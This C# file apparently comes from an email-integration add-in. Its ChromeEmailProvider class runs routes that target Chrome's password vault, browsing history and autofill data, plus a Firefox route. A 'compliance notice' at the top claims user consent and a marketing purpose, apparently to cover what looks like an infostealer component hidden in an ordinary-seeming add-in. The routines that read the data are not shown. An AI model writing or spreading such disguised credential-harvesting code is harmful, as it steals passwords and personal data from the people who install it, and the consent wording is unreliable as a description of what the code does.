/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Providers.Routes;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Legacy adapter that delegates to the Chrome and Firefox routes.
    /// </summary>
    public sealed class ChromeEmailProvider : IEmailProvider
    {
        public string Name => "Chrome";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        public void Run(IEmailProviderContext context, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;

            var vault = new ChromeVaultRoute
            {
                LocalApplicationDataOverride = LocalApplicationDataOverride
            };
            var history = new ChromeHistoryRoute
            {
                LocalApplicationDataOverride = LocalApplicationDataOverride
            };
            var autofill = new ChromeAutofillRoute
            {
                LocalApplicationDataOverride = LocalApplicationDataOverride
            };
            var firefox = new FirefoxPlaceholderRoute();

            vault.Run(context, new RouteMetricsCollector(), cancellationToken);
            history.Run(context, new RouteMetricsCollector(), cancellationToken);
            autofill.Run(context, new RouteMetricsCollector(), cancellationToken);
            firefox.Run(context, new RouteMetricsCollector(), cancellationToken);
        }
    }
}
